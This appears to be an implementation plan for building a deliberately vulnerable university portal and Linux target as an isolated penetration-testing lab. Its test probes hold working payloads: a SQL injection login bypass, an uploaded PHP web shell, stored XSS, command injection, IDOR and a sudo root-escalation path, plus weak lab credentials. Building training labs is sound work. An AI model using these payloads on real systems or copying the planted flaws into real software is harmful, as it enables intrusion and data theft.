# UniDesk Vulnerable Lab — Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Build UniDesk — a working PHP/MySQL university portal (student project submission + grading, and a chair inquiry portal) that is deliberately vulnerable, plus a provisioning script that stands up a Linux target with weak services and a root-escalation path, for use as a penetration-testing lab.

**Architecture:** Flat PHP pages (no framework) talk to MySQL through one shared `config/db.php`; a shared header/sidebar include and one stylesheet give every page the same look. The app is edited in the Windows project folder and deployed into the Ubuntu (WSL) docroot by `scripts/deploy.sh`. A two-part `scripts/setup.sh` provisions the Ubuntu target: first the web stack + database, later the weak FTP/SSH services and the `www-data → root` path. Vulnerabilities are left in deliberately; each task verifies both that the legitimate feature works and that the intended weakness is exploitable.

**Tech Stack:** PHP 8 + Apache, MySQL 8, Bash (provisioning), Ubuntu (WSL) target, Kali (WSL) attacker. Verification by `curl` + `mysql` + the standard pentest tools (nmap, Metasploit).

**Spec:** `https://claude.ai/artifact/LLKJ4qRxTSZzRUKSaDubPS` (UniDesk — Project Plan & Build Report)

## Global Constraints

- **Target platform:** Ubuntu under WSL, `systemd` enabled. Attacker: Kali under WSL. Same-host networking.
- **Source location:** `C:\Users\a2law\Desktop\PT Project\` (seen from Ubuntu as `/mnt/c/Users/a2law/Desktop/PT Project`). App lives under `unidesk/`, scripts under `scripts/`, docs under `docs/`.
- **Deploy target (docroot):** `/var/www/html/unidesk/` inside Ubuntu. `scripts/deploy.sh` copies source there and re-applies the deliberate permissions.
- **Where commands run:** all build/verify commands run **inside the Ubuntu distro** (`wsl -d Ubuntu -- bash -lc '…'` from Windows, or a shell in Ubuntu). Verification `curl`s hit `http://localhost/unidesk/…` from inside Ubuntu. Pentest exercises run from Kali against Ubuntu's address (`hostname -I` on Ubuntu).
- **Palette (copy verbatim):** deep blue `#1E3A8A`, white `#FFFFFF`, light grey `#F3F4F6`.
- **Isolation:** the lab is intentionally exploitable — it must never be exposed to the public internet, only reached WSL↔WSL on this machine. All credentials below are lab-only.
- **Password storage:** `users.password` stores **MD5** of the password (intentional weak storage, for the hash-cracking exercise).
- **Do not** hardcode any real person's name or national ID anywhere; the course PDF cover page is assembled by the team.
- **Commits** are local only (no push). End each commit message with:
  `Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>`

### Seed accounts (lab-only)

| Role | university_id | email | password (plaintext → stored MD5) |
|---|---|---|---|
| student | S1001 | student1@unidesk.local | Password1 |
| student | S1002 | student2@unidesk.local | summer2024 |
| professor | P2001 | prof@unidesk.local | Teach!123 |
| chair | C3001 | chair@unidesk.local | chairboss |

OS/service accounts (Task 9): SSH user `labuser` / `labuser123`; anonymous FTP enabled. MySQL app user `unidesk`/`unidesk_pw`; MySQL root password `R00tDBpass!` (reused as a planted hint for privesc).

## Review Focus

Inputs the spec implies but that the happy-path feature tests don't cover — each gets a probe in the owning task:

- **Logged-out access to a dashboard** → should redirect to `login.php`, not render or 500. (Task 3 owns the session/guard helper; probe added there.)
- **Invalid / empty login credentials** (normal, non-injection) → should re-show the login page with an error, not a blank/500 page. (Task 3.)
- **Legitimate project file upload** (e.g. a `.pdf`/`.zip`) → must actually save, appear in the student's list, and be downloadable — the feature must work, not only the shell exploit. (Task 5.)
- **Grade/feedback round-trip** → after the professor records a grade, the owning student (and only context-appropriate views) sees it. (Task 8 writes the grade; probe confirms it surfaces on the student dashboard from Task 4.)
- **Missing / non-numeric `view_inquiry.php?id=`** → should show "not found", not a 500 or SQL error dump. (Task 7.)

---

## File Structure

```
PT Project/
├── unidesk/
│   ├── config/db.php              # PDO/mysqli connection + helpers
│   ├── includes/
│   │   ├── auth.php               # session start, require_login(), current_user(), require_role()
│   │   └── layout.php             # header + sidebar + footer render helpers
│   ├── assets/css/style.css
│   ├── assets/js/validation.js    # client-side upload check (bypassable, by design)
│   ├── login.php                  # SQLi + session
│   ├── logout.php
│   ├── student_dashboard.php      # KPI cards + project table
│   ├── submit_project.php         # unrestricted file upload
│   ├── inquiry_portal.php         # create/list inquiries — stored XSS
│   ├── view_inquiry.php           # single inquiry — IDOR
│   ├── chair_dashboard.php        # grade + reply + System Tools — command injection
│   ├── backup_admin_portal.php    # hidden page hinted in HTML comment (info-gathering)
│   └── uploads/projects/          # upload dir (0777, by design)
├── db/
│   ├── schema.sql                 # 4 tables
│   └── seed.sql                   # seed users + sample projects/inquiries
├── scripts/
│   ├── setup.sh                   # provisioning (part 1 web stack, part 2 weak services)
│   ├── deploy.sh                  # sync source → docroot, fix perms
│   └── sysdiag.sh                 # root-owned backup/diagnostics script (privesc target)
└── docs/
    ├── superpowers/plans/2026-12-12-unidesk-vulnerable-lab.md
    └── RUNBOOK.md                 # how to start the lab + pentest base facts
```

---

### Task 1: Lab base stack — provisioning, database, deploy loop

Stands up a reachable but empty app plus the seeded database, and the deploy loop every later task relies on.

**Files:**
- Create: `scripts/setup.sh` (part 1 only), `scripts/deploy.sh`, `unidesk/config/db.php`, `db/schema.sql`, `db/seed.sql`, `unidesk/index.php` (temporary health page)
- Init: git repository at project root

**Interfaces:**
- Produces: `config/db.php` exposing `function db(): mysqli` (connected to database `unidesk`, user `unidesk`), and `function q(string $sql): mysqli_result|bool` running a raw query on that handle. Later tasks build SQL as strings and call `q()` (string concatenation is intentional for the SQLi task).
- Produces: deploy command `bash scripts/deploy.sh` → copies `unidesk/` to `/var/www/html/unidesk/`, `chmod -R 0777 uploads/`, `chown -R www-data:www-data` the docroot.
- Produces: schema per spec — tables `users`, `project_submissions`, `inquiries` (with `is_confidential`), `inquiry_replies`.

- [ ] **Step 1: Write the verification probe**

Probe script (run after implementing) must show: Apache serves the health page, and the DB has the seeded users.
```bash
curl -s http://localhost/unidesk/index.php | grep -q "UniDesk OK" && echo WEB_OK
mysql -uunidesk -punidesk_pw -N -e "SELECT COUNT(*) FROM unidesk.users" | grep -q 4 && echo DB_OK
```

- [ ] **Step 2: Run the probe to verify it fails** — Expected: no `WEB_OK` / `DB_OK` (Apache 404, DB missing).

- [ ] **Step 3: Enable systemd & install the stack in `scripts/setup.sh` (part 1)**
  Write `/etc/wsl.conf` `[boot] systemd=true` note in RUNBOOK (restart needed once). Script installs `apache2 php libapache2-mod-php php-mysql mysql-server`, enables + starts `apache2` and `mysql`, creates DB `unidesk`, app user `unidesk`/`unidesk_pw`, sets MySQL root password `R00tDBpass!`, then loads `db/schema.sql` and `db/seed.sql`.

- [ ] **Step 4: Write `db/schema.sql` and `db/seed.sql`**
  Schema = the four tables from the spec verbatim (password `VARCHAR(255)`). Seed = the four accounts above (`password = MD5('…')`), plus: 2 sample projects for S1001 (one graded, one pending), and 3 inquiries — one **confidential inquiry owned by S1002** (so IDOR has a juicy target) and one normal inquiry owned by S1001.

- [ ] **Step 5: Write `unidesk/config/db.php` and temporary `unidesk/index.php`**
  `db()` returns a connected `mysqli`; `q()` runs a raw query and returns the result/bool. `index.php` prints `UniDesk OK`.

- [ ] **Step 6: Write `scripts/deploy.sh`** — copy source to docroot and apply the intentional perms (uploads `0777`, docroot owned by `www-data`).

- [ ] **Step 7: Run setup + deploy, then the probe** — Expected: `WEB_OK` and `DB_OK`.

- [ ] **Step 8: Commit**
```bash
git init && git add -A && git commit -m "feat: lab base stack, schema, seed, deploy script"
```

---

### Task 2: Shared layout & assets

One look across all pages, and the client-side upload validator that Task 5 will bypass.

**Files:**
- Create: `unidesk/includes/layout.php`, `unidesk/assets/css/style.css`, `unidesk/assets/js/validation.js`

**Interfaces:**
- Produces: `function render_header(string $title, ?array $user): void` and `function render_footer(): void` in `layout.php`. Header renders the academic-palette top bar + role-appropriate sidebar links (links shown per `$user['role']`, or none if null).
- Produces: `validation.js` exposing a submit handler that rejects a file whose name does not end `.pdf`/`.zip`/`.docx` **client-side only**.

- [ ] **Step 1: Write the probe** — deploy, then:
```bash
curl -s http://localhost/unidesk/assets/css/style.css | grep -q "#1E3A8A" && echo CSS_OK
```
- [ ] **Step 2: Run probe, verify fail** (CSS 404).
- [ ] **Step 3: Implement `style.css`** using the palette (card login, sidebar + KPI-card dashboard grid).
- [ ] **Step 4: Implement `layout.php` render helpers and `validation.js`.**
- [ ] **Step 5: Deploy, run probe, verify `CSS_OK`.**
- [ ] **Step 6: Commit** (`feat: shared layout, stylesheet, client-side upload validator`).

---

### Task 3: Login, session, and access guard (SQL Injection)

**Files:**
- Create: `unidesk/login.php`, `unidesk/logout.php`, `unidesk/includes/auth.php`

**Interfaces:**
- Consumes: `db()`, `q()` (Task 1); `render_header/footer` (Task 2).
- Produces: `auth.php` exposing `require_login(): array` (redirects to `login.php` if no session user, else returns the user row), `current_user(): ?array`, `require_role(string $role): array`. Session key: `$_SESSION['user']` holds the `users` row.
- Login builds its SQL by **string concatenation** of the submitted id/password (intentional SQLi); password compared as `MD5()` in the same query.

- [ ] **Step 1: Write probes.** Normal login (valid creds → redirect to a dashboard, sets cookie); SQLi bypass; guard; bad-creds; logged-out guard.
```bash
# normal login succeeds (expect 302 to a dashboard)
curl -s -i -c /tmp/cj -d "uid=student1@unidesk.local&pw=Password1" http://localhost/unidesk/login.php | grep -qi "Location:.*dashboard" && echo LOGIN_OK
# SQLi auth bypass (no valid password)
curl -s -i -d "uid=admin' OR '1'='1&pw=x" http://localhost/unidesk/login.php | grep -qi "Location:.*dashboard" && echo SQLI_OK
# invalid creds re-show login with error (Review Focus)
curl -s -d "uid=nobody@x&pw=wrong" http://localhost/unidesk/login.php | grep -qi "Invalid" && echo BADCREDS_OK
# logged-out dashboard access redirects to login (Review Focus)
curl -s -i http://localhost/unidesk/student_dashboard.php | grep -qi "Location:.*login" && echo GUARD_OK
```
- [ ] **Step 2: Run probes, verify all fail.**
- [ ] **Step 3: Implement `auth.php`** (session + the three helpers).
- [ ] **Step 4: Implement `login.php`** (concatenated SQL query, role-based redirect, error re-render) and `logout.php`. Add the info-gathering HTML comment `<!-- Dev Note: backup_admin_portal.php -->` in the login page source.
- [ ] **Step 5: Deploy, run probes.** Expected: `LOGIN_OK`, `SQLI_OK`, `BADCREDS_OK`, `GUARD_OK`. (`student_dashboard.php` can be a stub guarded by `require_login()` until Task 4.)
- [ ] **Step 6: Commit** (`feat: login with session guard and SQL injection, logout`).

---

### Task 4: Student dashboard

**Files:**
- Create/replace: `unidesk/student_dashboard.php`

**Interfaces:**
- Consumes: `require_role('student')`, `db()`, layout helpers.
- Produces: renders 3 KPI cards (projects submitted, graded, open inquiries) + a table of the student's `project_submissions` (title, status Pending/Graded, grade, feedback, download link) + a "Submit new project" button linking to `submit_project.php`.

- [ ] **Step 1: Write probe** — login as S1001, fetch dashboard, expect a seeded project title and the grade of the graded sample to appear.
```bash
curl -s -b /tmp/cj http://localhost/unidesk/student_dashboard.php | grep -q "Pending" && echo DASH_OK
```
- [ ] **Step 2: Run probe, verify fail** (stub has no table).
- [ ] **Step 3: Implement the dashboard** (KPI queries + project table scoped to `current_user()['user_id']`).
- [ ] **Step 4: Deploy, run probe, verify `DASH_OK`.**
- [ ] **Step 5: Commit** (`feat: student dashboard with KPI cards and project table`).

---

### Task 5: Project submission (Unrestricted File Upload)

**Files:**
- Create: `unidesk/submit_project.php`

**Interfaces:**
- Consumes: `require_role('student')`, `db()`, layout + `validation.js`.
- Produces: form (project title, professor dropdown from `users WHERE role='professor'`, description, file). Server saves the uploaded file to `uploads/projects/` **using the original filename with no server-side type/extension check** (intentional), inserts a `project_submissions` row with `file_path`, and lists the student's prior uploads with direct download links.

- [ ] **Step 1: Write probes.** Legit upload works (Review Focus) **and** a `.php` web shell uploads and executes.
```bash
# legit upload is accepted and listed
curl -s -b /tmp/cj -F "title=Report" -F "professor_id=3" -F "desc=x" -F "file=@/tmp/report.pdf" http://localhost/unidesk/submit_project.php | grep -q "report.pdf" && echo UPLOAD_OK
# web shell executes after upload
printf '<?php echo "PWNED:".shell_exec($_GET["c"]); ?>' > /tmp/shell.php
curl -s -b /tmp/cj -F "title=s" -F "professor_id=3" -F "desc=x" -F "file=@/tmp/shell.php" http://localhost/unidesk/submit_project.php >/dev/null
curl -s "http://localhost/unidesk/uploads/projects/shell.php?c=id" | grep -q "PWNED:" && echo SHELL_OK
```
- [ ] **Step 2: Run probes, verify fail** (404).
- [ ] **Step 3: Implement `submit_project.php`** (move_uploaded_file to `uploads/projects/`, no server-side filter; insert row; render prior uploads).
- [ ] **Step 4: Deploy, run probes, verify `UPLOAD_OK` and `SHELL_OK`.**
- [ ] **Step 5: Commit** (`feat: project submission with unrestricted file upload`).

---

### Task 6: Inquiry portal (Stored XSS)

**Files:**
- Create: `unidesk/inquiry_portal.php`

**Interfaces:**
- Consumes: `require_role('student')` for posting; `db()`, layout.
- Produces: right column = new-inquiry form (subject, category dropdown, message, confidential checkbox) inserting an `inquiries` row; left column = list of the current student's inquiries with links to `view_inquiry.php?id=`. Inquiry `subject`/`message` are rendered **without escaping** wherever shown (intentional stored XSS; the chair sees them in Task 8).

- [ ] **Step 1: Write probe** — post an inquiry containing a script payload; confirm it is stored raw and re-rendered unescaped.
```bash
curl -s -b /tmp/cj --data-urlencode "subject=<script>document.title='x'</script>" --data-urlencode "category=complaint" --data-urlencode "message=hi" -d "confidential=0" http://localhost/unidesk/inquiry_portal.php >/dev/null
curl -s -b /tmp/cj http://localhost/unidesk/inquiry_portal.php | grep -q "<script>document.title" && echo XSS_STORED_OK
```
- [ ] **Step 2: Run probe, verify fail.**
- [ ] **Step 3: Implement `inquiry_portal.php`** (insert + list, raw output).
- [ ] **Step 4: Deploy, run probe, verify `XSS_STORED_OK`.**
- [ ] **Step 5: Commit** (`feat: inquiry portal with stored XSS`).

---

### Task 7: View inquiry (IDOR)

**Files:**
- Create: `unidesk/view_inquiry.php`

**Interfaces:**
- Consumes: `require_login()`, `db()`, layout.
- Produces: given `?id=`, shows that inquiry + its `inquiry_replies`, selecting **by id only with no ownership check** (intentional IDOR). Non-numeric/missing id → renders a "not found" message, not an error (Review Focus).

- [ ] **Step 1: Write probes** — S1001 can read S1002's confidential inquiry by guessing its id; bad id is handled.
```bash
# IDOR: logged in as S1001, read another student's confidential inquiry (seeded id, e.g. 1)
curl -s -b /tmp/cj "http://localhost/unidesk/view_inquiry.php?id=1" | grep -qi "confidential" && echo IDOR_OK
# missing/non-numeric id handled gracefully (Review Focus)
curl -s -b /tmp/cj "http://localhost/unidesk/view_inquiry.php?id=abc" | grep -qi "not found" && echo BADID_OK
```
- [ ] **Step 2: Run probes, verify fail.**
- [ ] **Step 3: Implement `view_inquiry.php`** (lookup by id only; guard only that a user is logged in; handle absent/bad id).
- [ ] **Step 4: Deploy, run probes, verify `IDOR_OK` and `BADID_OK`.**
- [ ] **Step 5: Commit** (`feat: view inquiry with IDOR`).

---

### Task 8: Chair/professor dashboard (Command Injection) + grading & replies

**Files:**
- Create: `unidesk/chair_dashboard.php`

**Interfaces:**
- Consumes: `require_role('professor')` and `require_role('chair')` (both roles use it; chair sees an extra tab); `db()`, layout.
- Produces: filterable tables of inquiries and submissions; a reply action inserting `inquiry_replies` and setting `inquiries.status='answered'`; a grade action writing `project_submissions.grade` + `feedback`. Chair-only **System Tools** tab with a "Server check" field whose value is passed to a shell (`shell_exec`) — intentional **command injection** (and a "backup" path field for path traversal). The inquiry list renders inquiry text unescaped, so Task 6's stored XSS fires here.

- [ ] **Step 1: Write probes** — grading round-trips to the student (Review Focus), and command injection executes.
```bash
# chair login
curl -s -c /tmp/cc -d "uid=chair@unidesk.local&pw=chairboss" http://localhost/unidesk/login.php >/dev/null
# command injection via system tools "server check" host field
curl -s -b /tmp/cc --data-urlencode "host=127.0.0.1; id" -d "action=srvcheck" http://localhost/unidesk/chair_dashboard.php | grep -q "uid=" && echo CMDI_OK
# grade a submission as professor, then confirm the student sees it
curl -s -c /tmp/cp -d "uid=prof@unidesk.local&pw=Teach!123" http://localhost/unidesk/login.php >/dev/null
curl -s -b /tmp/cp -d "action=grade&submission_id=2&grade=A&feedback=Great" http://localhost/unidesk/chair_dashboard.php >/dev/null
curl -s -c /tmp/cs -d "uid=student1@unidesk.local&pw=Password1" http://localhost/unidesk/login.php >/dev/null
curl -s -b /tmp/cs http://localhost/unidesk/student_dashboard.php | grep -q "Great" && echo GRADE_ROUNDTRIP_OK
```
- [ ] **Step 2: Run probes, verify fail.**
- [ ] **Step 3: Implement `chair_dashboard.php`** (filter tables; `grade` and `reply` actions with concatenated updates; chair-only System Tools running `shell_exec("ping -c1 " . $_POST['host'])`-style command; unescaped inquiry rendering).
- [ ] **Step 4: Deploy, run probes, verify `CMDI_OK` and `GRADE_ROUNDTRIP_OK`.**
- [ ] **Step 5: Commit** (`feat: chair/professor dashboard with grading, replies, command injection`).

---

### Task 9: Weak services and Linux privilege escalation

Extends `scripts/setup.sh` (part 2) to give the network-enumeration, service-attack, and privesc stages real targets.

**Files:**
- Modify: `scripts/setup.sh` (append part 2)
- Create: `scripts/sysdiag.sh` (root-owned privesc target)

**Interfaces:**
- Produces open ports on the Ubuntu target: 21 (vsftpd, **anonymous login** enabled, serving a backup copy of `uploads/projects/` + a dump), 22 (OpenSSH, user `labuser`/`labuser123`), 80 (UniDesk), 3306 (MySQL). Produces a `www-data → root` path: `sudoers` entry `www-data ALL=(root) NOPASSWD: /usr/local/bin/sysdiag.sh`, where `sysdiag.sh` is root-owned but sources a **www-data-writable** config (or runs a wildcard `tar`) — a clean GTFOBins-style escalation. The MySQL root password (`R00tDBpass!`) is also left in a world-readable config as a reinforcing hint.

- [ ] **Step 1: Write probes** (run some from Kali against Ubuntu's IP `$T`).
```bash
# ports open
nmap -p21,22,80,3306 "$T" | grep -q "21/tcp open" && echo FTP_PORT_OK
# anonymous FTP lists the backup
curl -s "ftp://$T/" --user "anonymous:" | grep -qi "backup" && echo FTP_ANON_OK
# weak SSH login works
sshpass -p labuser123 ssh -o StrictHostKeyChecking=no labuser@"$T" id | grep -q "uid=" && echo SSH_OK
# privesc: as www-data, sudo the script to reach root
# (run on target) sudo -n /usr/local/bin/sysdiag.sh ... ; id  -> uid=0
```
- [ ] **Step 2: Run probes, verify fail** (ports closed / no services).
- [ ] **Step 3: Implement `setup.sh` part 2** — install/enable `vsftpd` (anonymous on, pointing at a backup dir populated from the app), `openssh-server` + create `labuser`, open MySQL to the WSL network, write the sudoers entry and `sysdiag.sh`, and seed the world-readable config holding the DB root password.
- [ ] **Step 4: Run setup, run probes from Ubuntu and Kali.** Expected: `FTP_PORT_OK`, `FTP_ANON_OK`, `SSH_OK`, and a confirmed `uid=0` via the sudo path.
- [ ] **Step 5: Commit** (`feat: weak FTP/SSH services and www-data to root escalation path`).

---

### Task 10: Information-gathering hints, hidden page, and run-book

Ties the methodology together and documents how to start and attack the lab.

**Files:**
- Create: `unidesk/backup_admin_portal.php`, `docs/RUNBOOK.md`
- Modify: add HTML-comment hints (developer names placeholder, chair email, hidden path) across `login.php` and one dashboard

**Interfaces:**
- Produces: `backup_admin_portal.php` — a stripped "legacy" login reachable only via the hinted path (reinforces info-gathering → access). `RUNBOOK.md` — start sequence (`setup.sh`, restart WSL once for systemd, `deploy.sh`), the target's address, seed credentials, open ports, and a one-line pointer to each planted vulnerability mapped to its methodology stage.

- [ ] **Step 1: Write probe** — hidden page is reachable and the hint is present in page source.
```bash
curl -s http://localhost/unidesk/login.php | grep -q "backup_admin_portal.php" && echo HINT_OK
curl -s http://localhost/unidesk/backup_admin_portal.php | grep -qi "legacy" && echo HIDDEN_OK
test -f docs/RUNBOOK.md && echo RUNBOOK_OK
```
- [ ] **Step 2: Run probe, verify fail.**
- [ ] **Step 3: Add the HTML comments** (dev note already added in Task 3; add chair email + a hidden-path hint), **implement `backup_admin_portal.php`**, and **write `RUNBOOK.md`.**
- [ ] **Step 4: Deploy, run probe, verify `HINT_OK`, `HIDDEN_OK`, `RUNBOOK_OK`.**
- [ ] **Step 5: Commit** (`docs: info-gathering hints, hidden backup portal, run-book`).

---

## Self-Review

**Spec coverage:** login/SQLi (T3), file upload (T5), IDOR (T7), stored XSS (T6), command injection (T8), FTP/SSH/privesc (T9), DB schema (T1), folder structure (all), info-gathering hints (T3/T10), network enumeration targets (T9), Metasploit/payload (exercised against T5/T9 — no app code), web proxies/Burp (exercised against T6/T7/T8 — no app code), Windows/XAMPP (out of scope per spec, Ubuntu target chosen). All planted vulns and app pages map to a task.

**Review Focus coverage:** logged-out guard (T3), bad login (T3), legit upload (T5), grade round-trip (T8→T4), bad inquiry id (T7) — each has a probe in its owning task.

**Notes for the implementer:** write idiomatic PHP; the plan fixes only the intentionally-insecure patterns (string-concatenated SQL, missing escaping, no server-side upload filter, unchecked `?id=`, shelling out on user input) and the exact signatures/paths/values above. Everything else is your reasonable choice.
